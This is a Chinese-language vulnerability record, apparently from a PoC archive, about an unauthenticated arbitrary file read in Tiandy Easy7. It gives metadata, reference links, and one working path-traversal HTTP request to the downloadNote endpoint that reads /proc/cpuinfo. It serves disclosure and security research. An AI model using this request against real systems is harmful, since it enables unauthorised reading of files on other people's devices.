---
title: 天地伟业Easy7 downloadNote 任意文件读取
cve: ''
severity: 高危
type: 任意文件读取
vendor: 天地伟业
product: 天地伟业Easy7
published: '2025-10-27'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10295.html
biupoc_url: https://poc.biu.life/ti/UGF4EPpsbKnB3ar5neF46rjvO6fd_0UvKvtNCseFovZFHpqNpmSfrPLsJWlMyQtIUEQKb8Z9eIlpR4f7mrrerPdbHA-ZJ4L3RcPg5A
references:
- https://mrxn.net/jswz/easy7-file-downloadNote-file-read.html
- https://cn-sec.com/archives/4701388.html
- https://ddpoc.com/DVB-2025-10295.html
- https://security.zone.ci/secarticles/wx/508396.html
- https://www.gm7.org/archives/50414
- https://mrxn.net/tag/%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96
- https://cn-sec.com/archives/5090225.html
- https://zone.ci/secarticles/wx/508396.html
---

# 天地伟业Easy7 downloadNote 任意文件读取

> 数据来源：[BiuPoC](https://poc.biu.life/ti/UGF4EPpsbKnB3ar5neF46rjvO6fd_0UvKvtNCseFovZFHpqNpmSfrPLsJWlMyQtIUEQKb8Z9eIlpR4f7mrrerPdbHA-ZJ4L3RcPg5A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意文件读取
- **影响产品**：天地伟业Easy7
- **收录日期**：2025-10-27
- **PoC 状态**：Public

## 描述

天地伟业Easy7在特定接口存在任意文件读取，未授权用户可构造特殊请求读取系统内任意文件数据。

## PoC

```http
GET /Easy7/rest/file/downloadNote?fileName=../../../../../../proc/cpuinfo&fullName=cpuinfo HTTP/1.1
```

独立文件：[`pocs/2025/2025_天地伟业easy7-downloadnote-任意文件读取.http`](../../pocs/2025/2025_天地伟业easy7-downloadnote-任意文件读取.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-10295.html
- https://mrxn.net/jswz/easy7-file-downloadNote-file-read.html
- https://cn-sec.com/archives/4701388.html
- https://ddpoc.com/DVB-2025-10295.html
- https://security.zone.ci/secarticles/wx/508396.html
- https://www.gm7.org/archives/50414
- https://mrxn.net/tag/%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96
- https://cn-sec.com/archives/5090225.html
- https://zone.ci/secarticles/wx/508396.html
